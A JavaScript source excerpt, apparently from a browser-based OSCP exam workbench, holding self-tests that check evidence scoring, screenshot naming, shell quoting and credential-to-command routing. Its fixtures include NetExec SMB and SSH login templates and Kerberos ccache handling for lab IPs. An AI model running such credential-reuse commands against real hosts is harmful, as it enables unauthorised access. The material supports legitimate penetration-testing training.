 ['Evidence closure ko methodology se upar rakha gaya hai',()=>{const saved={targets,credentials,evidenceVault,activeTargetId};try{const t=upgradeV16Target({id:'a',ip:'1.2.3.4',role:'linux',status:{foothold:true},signals:['linux-shell'],path:[],findings:[],timeline:[],evidence:{}});targets=[t];credentials=[];evidenceVault=[];activeTargetId='a';const a=v15ScoreActions(t)[0];return[!!a&&a.score>=90,a?`${a.score}:${a.title}`:'none']}finally{targets=saved.targets;credentials=saved.credentials;evidenceVault=saved.evidenceVault;activeTargetId=saved.activeTargetId}}],
 ['Safe repair preview non-destructive hai',()=>{const before=JSON.stringify(targets),r=v15SafeRepairPreview();return[JSON.stringify(targets)===before,`preview=${r.length}`]}],
 ['Reproduction gate ko commands chahiye',()=>{const t=upgradeV16Target({id:'a',ip:'1.2.3.4',status:{foothold:true},signals:[],path:[],findings:[],timeline:[],report:{title:'x',foothold:'a long enough foothold description',privesc:'',commands:'',screens:'',remediation:''},journal:[],evidence:{}});return[v15ReproItems(t).some(x=>x.l.startsWith('Exact commands')&&!x.ok),v15ReproItems(t).map(x=>`${x.ok?'1':'0'}:${x.l}`).join('|')]}]
 ,['Screenshot filename target-specific aur sanitized hai',()=>{const x=captureFileName({host:'DC 01 / Lab'},'proof');return[/^DC-01-LAB_proof_\d{8}-\d{4}Z\.png$/.test(x),x]}] /* #909 contract: TARGET_kind_YYYYMMDD-HHMMZ.png (UTC stamp), not the old lowercase original-path name. */
 ,['Cross-target risk unbanked access detect karta hai',()=>{const saved={targets,credentials,autosnapshots};try{targets=[upgradeV16Target({id:'risk',ip:'10.10.10.8',status:{foothold:true},signals:[],path:[],findings:[],timeline:[],evidence:{}})];credentials=[];autosnapshots=[];const r=simpleRiskSummary();return[r.atRiskTargets.length===1&&r.lastSnapshot===0,`atRisk=${r.atRiskTargets.length}, snapshot=${r.lastSnapshot}`]}finally{targets=saved.targets;credentials=saved.credentials;autosnapshots=saved.autosnapshots}}]
 ,['Tool arsenal ki broad coverage hai',()=>[TOOL_ARSENAL.length>=65,`tools=${TOOL_ARSENAL.length}`]]
 ,['Tool arsenal IDs unique hain',()=>{const n=new Set(TOOL_ARSENAL.map(x=>x.id)).size;return[n===TOOL_ARSENAL.length,`unique=${n}/${TOOL_ARSENAL.length}`]}]
 ,['Tool cards me zaroori decision fields hain',()=>{const bad=TOOL_ARSENAL.filter(x=>!x.name||!x.category||!x.tier||!x.trigger||!x.command||!x.fallback);return[bad.length===0,bad.map(x=>x.id).join('|')||'complete']}]
 ,['Shell quoting khatarnak credential characters ko bacha ke rakhta hai',()=>{const raw="pa ss$!;'&()";const q=shQuote(raw);return[q.startsWith("'")&&q.endsWith("'")&&q.includes("'\"'\"'"),q]}]
 ,['Token kabhi password flags par route nahi hota',()=>{const out=credCommands({ip:'10.0.0.1'},{id:'x',user:'u',type:'token',secret:'bearer'},'SMB',[`nxc smb 10.0.0.1 -u {U} -p {P}`]).join('\n');return[!out.includes(' -p ')&&out.includes('aam OS passwords nahi hote'),out]}]
 ,['SSH key note kabhi key path nahi samjha jata',()=>{const out=credCommands({ip:'10.0.0.1'},{id:'x',user:'u',type:'SSH key',secret:'PRIVATE KEY MATERIAL'},'SSH',[`ssh {U}@10.0.0.1`]).join('\n');return[!out.includes('PRIVATE KEY MATERIAL')&&out.includes('asal key FILE ka path'),out]}]
 ,['ccache Kerberos-aware workflow par route hota hai',()=>{const out=credCommands({ip:'10.0.0.1'},{id:'x',user:'u',type:'ccache',secret:'/tmp/u.ccache'},'SMB',[`nxc smb 10.0.0.1 -u {U} -p {P}`]).join('\n');return[!out.includes(' -p ')&&out.includes('KRB5CCNAME'),out]}]
];
function runV16SelfTests(){const backTo=document.querySelector('.view.active')?.id||'simpleExamView';const rows=[];for(let i=0;i<V16_SELF_TESTS.length;i++){const [name,fn]=V16_SELF_TESTS[i];try{const [pass,observed]=fn();rows.push({i:i+1,name,pass:!!pass,observed:String(observed||'')})}catch(e){rows.push({i:i+1,name,pass:false,observed:e.name+': '+e.message})}}const pass=rows.filter(x=>x.pass).length,fail=rows.length-pass;window.__v15SelfTestSummary={total:rows.length,pass,fail,rows};
 /* Browser-smoke find (Dec 2026): the suite's own tests switch views —
    the command-builder routing test lands on commandsView, workbench
    tests on simpleExamView — so running the suite from the Self-Test
    view used to strand the user on simpleExamView (the nav sweep caught
    it: v15SelfTestView never became active). A diagnostic must not move
    the user: restore the entry view without adding history. The summary
    is already assigned above, so the v15 wrapper's once-per-load guard
    does not re-run the suite on the restore. */
 try{if(document.querySelector('.view.active')?.id!==backTo)switchView(backTo,{history:false})}catch(e){}const _sts=$('#v15TestSummary');if(_sts)_sts.innerHTML=`<div><b>${rows.length}</b><br><span class="tiny">tests</span></div><div><b class="v15Pass">${pass}</b><br><span class="tiny">pass</span></div><div><b class="v15Fail">${fail}</b><br><span class="tiny">fail</span></div>`;const _stb=$('#v15TestBody');if(_stb)_stb.innerHTML=rows.map(r=>`<tr><td>${r.i}</td><td><b>${esc(r.name)}</b></td><td>${esc(r.observed).slice(0,500)}</td><td class="${r.pass?'v15Pass':'v15Fail'}">${r.pass?'PASS':'FAIL'}</td></tr>`).join('');return window.__v15SelfTestSummary}

/* Session payload/restore final V19 wrapper. */
const v15SessionBase=sessionPayload;sessionPayload=function(includeSecrets=false){const o=v15SessionBase(includeSecrets);o.app='OSCP-V19';o.version=SESSION_SCHEMA_VERSION;o.ruleSnapshot=V16_RULE_VERIFIED;return o};
const v15RestoreBase=restoreV9Payload;restoreV9Payload=function(o){v15RestoreBase(o);targets=targets.map(upgradeV16Target);saveTargets();renderV16()};

/* Switch/render integration. */
let __initialHeavyDone=false;function scheduleInitialHeavyRenders(){if(__initialHeavyDone)return;__initialHeavyDone=true;const run=()=>setTimeout(()=>{renderAllV14();renderV16Disaster();renderV16();window.OSCP_INITIAL_RENDER_READY=true},120);if(document.readyState==='complete')run();else window.addEventListener('load',run,{once:true})}
const v15SwitchBase=switchView;switchView=function(id){v15SwitchBase(id);if(id==='v15ChainView')renderV16Chain();if(id==='v15DisasterView')renderV16Disaster();scheduleInitialHeavyRenders()};
window.__OSCP_CORE_STAGE__='complete';